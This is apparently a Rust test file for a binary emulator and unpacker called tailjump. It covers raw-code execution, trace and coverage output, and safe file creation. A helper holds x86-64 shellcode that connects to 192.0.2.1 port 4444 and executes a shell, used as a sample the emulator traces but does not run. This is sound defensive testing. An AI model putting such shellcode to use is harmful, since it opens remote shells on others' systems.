/*
 * @file observing.rs
 * @brief Tests of the options for traces, coverage and bare code.
 * @author Santiago Caicedo
 * @date 2026-12-27
 * @since 0.5.0
 * @copyright Apache-2.0
 */

//! @brief Tests of the options for traces, coverage and bare code.

use std::fs;
use std::path::{Path, PathBuf};

use crate::support::{command, complaint, json, program, stdout, write};
use crate::unpack::packed;

/// @brief Shellcode that connects to 192.0.2.1, port 4444, and asks for a shell
/// whose name clears the terminal.
///
/// @return The code.
pub fn shellcode() -> Vec<u8> {
    [
        // mov eax, 42; mov edi, 3; lea rsi, [address]; mov edx, 16; syscall
        &b"\xb8\x2a\0\0\0\xbf\x03\0\0\0\x48\x8d\x35\x19\0\0\0\xba\x10\0\0\0\x0f\x05"[..],
        // mov eax, 59; lea rdi, [path]; xor esi, esi; xor edx, edx; syscall
        b"\xb8\x3b\0\0\0\x48\x8d\x3d\x16\0\0\0\x31\xf6\x31\xd2\x0f\x05",
        b"\x02\0\x11\x5c\xc0\0\x02\x01\0\0\0\0\0\0\0\0",
        b"/bin/\x1b[2Jsh\0",
    ]
    .concat()
}

/// @brief A path of the tests where there is nothing.
///
/// @param name Name of the file, which no other test uses.
///
/// @return The path.
pub fn free(name: &str) -> PathBuf {
    let path = PathBuf::from(env!("CARGO_TARGET_TMPDIR")).join(name);
    if fs::symlink_metadata(&path).is_ok() {
        fs::remove_file(&path).expect("it is a file of the last run");
    }
    path
}

/// @brief The text of a path.
///
/// @param path The path.
///
/// @return The text.
pub fn text(path: &Path) -> &str {
    path.to_str().expect("the directory is UTF-8")
}

#[test]
fn bare_code_runs_and_says_what_it_wants() {
    let path = write("raw-shell", &shellcode());
    let shown = stdout(command("run", &path, &["--raw"]), 0);
    for line in [
        r"outcome      asked to run another program, /bin/\x1b[2Jsh, which the emulator does not run",
        "system calls: 2",
        "  0x400016  connect(sockfd=3, addr=192.0.2.1:4444, addrlen=16) = -1 EBADF",
        r#"  0x400028  execve(pathname="/bin/\x1b[2Jsh", argv=0x0, envp=0x0)"#,
    ] {
        assert!(shown.lines().any(|one| one == line), "{line}\n{shown}");
    }
    let moved = [
        "--raw", "--base", "0x10000", "--entry", "24", "--format", "json",
    ];
    let report = json(&stdout(command("run", &path, &moved), 0));
    assert_eq!(report["system_calls"]["total"], 1);
    assert_eq!(report["system_calls"]["calls"][0]["address"], "0x10028");

    // Without the option it is a file that Linux refuses.
    let line = complaint(&command("run", &path, &[]), 3);
    assert!(line.contains("ENOEXEC"), "{line}");
}

#[test]
fn bare_code_that_cannot_be_placed_is_a_usage_error() {
    let path = write("raw-place", b"\xf4");
    let empty = write("raw-empty", b"");
    for name in ["run", "unpack", "disasm"] {
        let line = complaint(&command(name, &path, &["--raw", "--base", "1"]), 2);
        assert!(line.ends_with("the address 0x1 is not a multiple of 4096"));
        let line = complaint(&command(name, &empty, &["--raw"]), 2);
        assert!(line.ends_with("it has no code"), "{line}");
        complaint(&command(name, &path, &["--base", "0x1000"]), 2);
    }
    let output = command("run", &path, &["--raw", "--entry", "1", "--format", "json"]);
    assert_eq!(json(&stdout(output, 2))["kind"], "raw_code");
    complaint(&command("run", &path, &["--entry", "1"]), 2);
}

#[test]
fn bare_code_is_disassembled() {
    let path = write("raw-disasm", b"\x31\xff\xc3");
    let shown = stdout(command("disasm", &path, &["--raw", "--base", "0x70000"]), 0);
    assert!(shown.contains("0x70000  31 ff"), "{shown}");
    assert!(shown.contains("0x70002  c3"), "{shown}");
}

#[test]
fn the_trace_and_the_coverage_are_new_files_for_their_owner() {
    let path = write("observe", &packed());
    for name in ["run", "unpack"] {
        let trace = free(&format!("observe-{name}.jsonl"));
        let coverage = free(&format!("observe-{name}.drcov"));
        let arguments = ["--trace", text(&trace), "--cov", text(&coverage)];
        let shown = stdout(command(name, &path, &arguments), 0);
        assert!(shown.contains(&format!("\ntrace        {}\n", text(&trace))));
        assert!(shown.contains(" records of blocks, "), "{shown}");
        assert!(shown.contains(&format!("\ncoverage     {}\n", text(&coverage))));
        let written = fs::read_to_string(&trace).expect("it was written");
        assert!(written.ends_with("\"instructions\":8}\n"), "{written}");
        let written = fs::read(&coverage).expect("it was written");
        assert!(written.starts_with(b"DRCOV VERSION: 2\n"));
        #[cfg(unix)]
        for file in [&trace, &coverage] {
            use std::os::unix::fs::PermissionsExt;
            let mode = fs::metadata(file)
                .expect("it is there")
                .permissions()
                .mode();
            assert_eq!(mode & 0o7777, 0o600);
        }
        // They are not overwritten, and nothing runs.
        for (option, file) in [("--trace", &trace), ("--cov", &coverage)] {
            let before = fs::read(file).expect("it is there");
            let line = complaint(&command(name, &path, &[option, text(file)]), 1);
            assert!(line.ends_with("exists already, and it is not overwritten"));
            assert_eq!(fs::read(file).expect("it is there"), before);
        }
    }
}

#[test]
fn the_same_path_twice_is_an_error_and_the_first_file_stays() {
    let path = write("observe-same", &program(None));
    let same = free("observe-same.out");
    let arguments = ["--trace", text(&same), "--cov", text(&same)];
    complaint(&command("run", &path, &arguments), 1);
    let kept = fs::read(&same).expect("the trace");
    assert!(kept.starts_with(b"{\"type\":\"start\""));
}

#[cfg(unix)]
#[test]
fn a_link_is_not_followed_by_the_trace() {
    let path = write("observe-link", &program(None));
    let target = free("observe-link.target");
    let link = free("observe-link.out");
    std::os::unix::fs::symlink(&target, &link).expect("it can be made");
    for option in ["--trace", "--cov"] {
        complaint(&command("run", &path, &[option, text(&link)]), 1);
        assert!(fs::symlink_metadata(&target).is_err());
    }
}

#[test]
fn a_program_that_does_not_start_leaves_no_trace() {
    let path = write("observe-bad", b"not a program");
    let trace = free("observe-bad.jsonl");
    complaint(&command("run", &path, &["--trace", text(&trace)]), 3);
    assert!(fs::symlink_metadata(&trace).is_err());
    let line = complaint(
        &command("run", &path, &["--trace", "/nonexistent/\x1b[2J"]),
        1,
    );
    assert!(line.contains(r"\x1b[2J"), "{line}");
}

#[test]
fn a_trace_that_is_cut_says_so() {
    let path = write("observe-cut", b"\xeb\xfe");
    let trace = free("observe-cut.jsonl");
    let detail = ["--raw", "--trace-detail", "instructions", "--trace"];
    let limits = ["--max-trace", "65536", "--max-instructions", "100000"];
    let arguments = [&detail[..], &[text(&trace)], &limits].concat();
    let shown = stdout(command("run", &path, &arguments), 5);
    assert!(shown.contains("\ninstructions 100000\n"), "{shown}");
    assert!(shown.contains("it reached --max-trace"), "{shown}");
    let written = fs::read_to_string(&trace).expect("it was written");
    assert!(written.len() <= 65536);
    let last = written.lines().last().expect("a record");
    assert_eq!(last, "{\"type\":\"cut\",\"limit\":65536}");
    // The first record and the last one need some room.
    let small = ["--raw", "--trace", text(&trace), "--max-trace", "65535"];
    complaint(&command("run", &path, &small), 2);
}

#[test]
fn a_file_without_a_directory_goes_to_the_current_one() {
    let path = write("observe-here", &packed());
    let names = [
        "observe-here.out",
        "observe-here.json",
        "observe-here.jsonl",
    ];
    let files = names.map(free);
    let output = crate::support::tailjump()
        .current_dir(env!("CARGO_TARGET_TMPDIR"))
        .arg("unpack")
        .arg(&path)
        .args(["-o", names[0], "--report", names[1], "--trace", names[2]])
        .output()
        .expect("the program starts");
    stdout(output, 0);
    for file in files {
        assert!(fs::metadata(&file).expect("it is there").len() > 0);
    }
    // These are not names of a new file.
    for (wrong, reason) in [
        ("..", "exists already"),
        ("/", "exists already"),
        ("/nonexistent/..", "cannot write /nonexistent/..: "),
    ] {
        let line = complaint(&command("unpack", &path, &["-o", wrong]), 1);
        assert!(line.contains(reason), "{line}");
    }
}

#[cfg(unix)]
#[test]
fn without_confinement_the_files_have_the_same_rules() {
    use std::os::unix::fs::{PermissionsExt, symlink};

    let path = write("observe-open", &packed());
    let bad = write("observe-open-bad", b"not a program");
    let target = free("observe-open.target");
    let link = free("observe-open.link");
    symlink(&target, &link).expect("it can be made");
    let old = write("observe-open.old", b"mine");
    for option in ["--trace", "--cov", "--output", "--report"] {
        let new = free("observe-open.new");
        let run = |path: &PathBuf, file: &Path| {
            command("unpack", path, &["--no-sandbox", option, text(file)])
        };
        // They have their name from the start, and none is left.
        complaint(&run(&bad, &new), 3);
        assert!(fs::symlink_metadata(&new).is_err(), "{option}");
        stdout(run(&path, &new), 0);
        let mode = fs::metadata(&new).expect("it is there").permissions();
        assert_eq!(mode.mode() & 0o7777, 0o600, "{option}");
        complaint(&run(&path, &old), 1);
        assert_eq!(fs::read(&old).expect("it is there"), b"mine");
        complaint(&run(&path, &link), 1);
        assert!(fs::symlink_metadata(&target).is_err(), "{option}");
    }
}

#[cfg(unix)]
#[cfg_attr(
    coverage,
    ignore = "the file with the coverage does not fit in the limit either"
)]
#[test]
fn a_disk_that_is_full_leaves_nothing_of_the_trace() {
    let path = write("observe-full", b"\xeb\xfe");
    // Without the signal, a file that reaches the limit is an error. The unit
    // is 512 or 1024 bytes, and the trace has more than a megabyte.
    let script = "trap '' XFSZ; ulimit -f 128; exec \"$@\"";
    for confined in [true, false] {
        let trace = free("observe-full.jsonl");
        let mut program = std::process::Command::new("sh");
        program.args(["-c", script, "sh", env!("CARGO_BIN_EXE_tailjump"), "run"]);
        program.args([text(&path), "--raw", "--max-instructions", "100000"]);
        program.args(["--trace-detail", "instructions", "--trace", text(&trace)]);
        if !confined {
            program.arg("--no-sandbox");
        }
        let line = complaint(&program.output().expect("it starts"), 1);
        let expected = format!("cannot write {}", text(&trace));
        assert!(line.contains(&expected), "{line}");
        assert!(fs::symlink_metadata(&trace).is_err());
    }
}

#[test]
fn the_shortest_trace_has_only_the_calls() {
    let path = write("observe-calls", &program(None));
    let trace = free("observe-calls.jsonl");
    let arguments = ["--trace-detail", "calls", "--trace", text(&trace)];
    let shown = stdout(command("run", &path, &arguments), 0);
    assert!(shown.contains(" records of calls, "), "{shown}");
    let written = fs::read_to_string(&trace).expect("it was written");
    assert!(written.starts_with("{\"type\":\"start\"") && written.contains("\"detail\":\"calls\""));
    assert_eq!(written.matches("\"type\":\"system_call\"").count(), 2);
    assert!(!written.contains("\"type\":\"block\""), "{written}");
}
